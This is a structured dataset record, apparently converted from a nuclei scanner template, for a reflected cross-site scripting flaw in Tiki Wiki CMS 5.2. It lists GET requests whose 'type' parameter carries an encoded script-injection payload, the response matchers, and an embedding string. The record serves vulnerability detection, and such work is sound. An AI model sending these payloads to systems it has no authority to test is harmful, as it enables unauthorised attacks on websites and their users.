# Slot: 6be88fd2ab3a4acc
## Domain
security/nuclei/high

## Invariant
Tiki Wiki CMS Groupware 5.2 - Cross-Site Scripting

## Context
tags: packetstorm, edb, xss, tikiwiki, vuln
cwe: CWE-79
provenance: nuclei-templates/http/vulnerabilities/other/tikiwiki-reflected-xss.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/tiki-5.2/tiki-edit_wiki_section.php?type=%22%3E%3Cscript%3Ealert(31337)%3C/script%3E', '{{BaseURL}}/tiki-edit_wiki_section.php?type=%22%3E%3Cscript%3Ealert(31337)%3C/script%3E']

## Gate
- status part=body values=[200] cond=or
- word part=body values=['<script>alert(31337)</script>'] cond=or
- word part=header values=['text/html'] cond=or

## Embedding
6OT7/hD19ALrBwP6BQ0EDfYQCP0R/wP19RH55/vTB/H++QMI/wMAFwYL7//+7AAH/f0H9fgSAP8UBPkB+vzaIQUW/QYB+gkJ+BgIFgL1BPfrAP3wBwIACwwC/AImBef1DPvyf/r//Q0Q7fDnAA7y8hPuEdwCAwULC/0YAgcM9gr/Bf0FBAcEBQbsAgIC+wn0/A//B/76Awvt8PoYExEHA/kD+iUI3Pki8ufhBvv6+fj3+/4HBvv5DgYG/PcIBf30+gcLAP31D+wdF/0D4f387f8E9vkE9f35ARMP/+YG3Zf3AAvp5APxARAlBvTR/gkH6QgOBPj08A0DKBYG7PsHEekDGAkJDQjlAf/cB/n++wf0/Qj7AAEI/gcGBAQJ9/MY/AX2GAAAHgYEBw4D9vYJDAkL/goM7A0T+/D08v4Q/aEKCQ0BAA3t5AcVCP31+xYV7QAD+gU7DgIL8RYEB+8BAwoBCQP1CwvyDe3xBAAF8Q7+/QTa/RUOAPP+Ag73CP/w

## Metadata
- source: marked
- severity: high
